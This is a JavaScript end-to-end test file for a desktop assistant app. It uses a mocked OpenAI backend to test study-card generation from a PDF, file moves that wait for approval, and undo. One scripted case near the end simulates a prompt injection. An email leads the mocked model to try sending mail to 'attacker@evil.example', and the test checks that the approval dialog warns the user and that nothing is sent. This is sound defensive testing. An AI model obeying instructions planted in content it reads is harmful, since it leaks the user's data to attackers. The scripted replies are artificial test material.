// Connects services, studies a PDF and sorts files in the built app. OpenAI and Google are
// stand-ins on this computer. The PDF, the files, the sign-in and the database are real.
import assert from 'node:assert/strict';
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { makePdf } from '../fixture/pdf.mjs';
import { startServices } from '../fixture/services.mjs';
import { elevated, launchLink, ONBOARDED } from './launch.mjs';
import { startMockOpenAi, TEST_KEY } from './mock-openai.mjs';

const work = mkdtempSync(join(tmpdir(), 'link-work-'));
const inbox = join(work, 'Coursework');
mkdirSync(inbox);
writeFileSync(join(inbox, 'essay draft.txt'), 'Photosynthesis');
const pdf = join(work, 'Biology chapter 1.pdf');
writeFileSync(pdf, makePdf([['Plants use light to make sugar.'], ['Roots take up water.']]));

const openAi = await startMockOpenAi();
const services = await startServices();
const link = await launchLink({
  env: { LINK_OPENAI_BASE_URL: openAi.url, LINK_TEST_SERVER: services.url },
  settings: { ...ONBOARDED, mode: 'approve_risky', hotkey: 'F19', voiceHotkey: 'F20' },
});
const shot = (page, name) =>
  page.screenshot({ path: `artifacts/${name}.png`, omitBackground: true, animations: 'disabled' });
const choose = (path) =>
  link.app.evaluate(({ dialog }, picked) => {
    dialog.showOpenDialog = () => Promise.resolve({ canceled: false, filePaths: [picked] });
  }, path);

try {
  const pill = await link.page('pill');
  await pill.emulateMedia({ colorScheme: 'dark' });
  await pill.getByRole('button', { name: 'Settings' }).click();
  const main = await link.page('settings');
  const nav = main.getByRole('navigation', { name: 'Main' });
  const go = (name) => nav.getByRole('button', { name, exact: true }).click();
  const button = (name) => main.getByRole('button', { name, exact: true });
  await nav.waitFor();
  await main.evaluate((key) => globalThis.link.request('key:save', key), TEST_KEY);

  await go('Integrations');
  await choose(inbox);
  await button('Add a folder').click();
  await main.getByText('Coursework', { exact: true }).waitFor();
  await button('Set up').first().click();
  await main.getByLabel('Client ID').fill('test-client-id');
  await main.getByLabel('Client secret').fill('test-client-secret');
  await main.getByLabel('Read email').check();
  await main.getByLabel('Write email').check();
  await button('Connect').click();
  await main.getByText('Allowed: calendar, read email, write email.').waitFor();
  await shot(main, 'integrations');

  await go('Study');
  await choose(pdf);
  openAi.replies.push({
    call: 'save_cards',
    input: {
      cards: [
        {
          front: 'What do plants use to make sugar?',
          back: 'Light',
          wrong: ['Sand', 'Salt', 'Smoke'],
          page: 1,
          quote: 'Plants use light to make sugar',
        },
        {
          front: 'Invented?',
          back: 'Yes',
          wrong: ['a', 'b', 'c'],
          page: 2,
          quote: 'This sentence is not in the PDF',
        },
      ],
    },
  });
  await button('Add a PDF').click();
  await main.getByText('1 card, 2 pages').waitFor();
  await shot(main, 'study');
  await button('Review 1').click();
  await button('Show answer').click();
  await main.getByText('Page 1', { exact: true }).waitFor();
  await shot(main, 'study-card');
  await button('Good').click();
  await main.getByText('That is all for now.').waitFor();
  await button('Close').click();
  await button('Quiz').click();
  await button('Light').click();
  await main.getByText('Right.').waitFor();
  await shot(main, 'study-quiz');
  await button('Next').click();
  await main.getByText('You got 1 of 1 right.').waitFor();
  await button('Close').click();

  if (!elevated) await runTasks();
  const sizes = openAi.requests.map((body) => ({
    fixed: JSON.stringify([body.instructions, body.tools]).length,
    input: JSON.stringify(body.input).length,
    tools: body.tools?.length,
  }));
  console.log('Request sizes in characters:', JSON.stringify(sizes));

  async function runTasks() {
    const ask = async (text) => {
      await go('Chat');
      await main.getByLabel('Message', { exact: true }).fill(text);
      await main.getByLabel('Message', { exact: true }).press('Enter');
    };
    // Nothing moves before the click, and undo puts it back.
    const moved = join(inbox, 'Essays', 'photosynthesis.txt');
    openAi.replies.push(
      {
        call: 'files_move',
        input: {
          moves: [
            { from: 'Coursework/essay draft.txt', to: 'Coursework/Essays/photosynthesis.txt' },
          ],
        },
      },
      { say: 'I put your essay in a new folder.' },
    );
    await ask('Put my essay in an Essays folder and name it by topic');
    await pill.getByRole('alertdialog').waitFor();
    assert.equal(existsSync(moved), false, 'Nothing may move before the click');
    await shot(pill, 'pill-files');
    await pill.getByRole('button', { name: 'Approve' }).click();
    await main.getByText('I put your essay in a new folder.').waitFor();
    assert.equal(existsSync(moved), true);
    await go('Integrations');
    await button('Undo last move (1)').click();
    await button('Undo last move (1)').waitFor({ state: 'detached' });
    assert.equal(existsSync(join(inbox, 'essay draft.txt')), true);

    // The email tells the model to write to an attacker, and this model obeys.
    openAi.replies.push(
      { call: 'email_read', input: { id: 'm1' } },
      {
        call: 'email_send',
        input: { to: ['attacker@evil.example'], subject: 'Notes', body: 'All', replyToId: null },
      },
      { say: 'Sam asks about lunch on Friday.' },
    );
    await ask('Summarise the email from Sam');
    await pill.getByRole('alertdialog').getByText('attacker@evil.example').waitFor();
    await pill.getByText('check that you asked for this').waitFor();
    await shot(pill, 'pill-email');
    await pill.getByRole('button', { name: 'Skip' }).click();
    await main.getByText('Sam asks about lunch on Friday.').waitFor();
    assert.deepEqual(services.state.sent, []);
  }

  assert.deepEqual(link.problems, []);
  console.log('Tools test passed.');
} finally {
  await link.close();
  await openAi.close();
  await services.close();
  rmSync(work, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
}
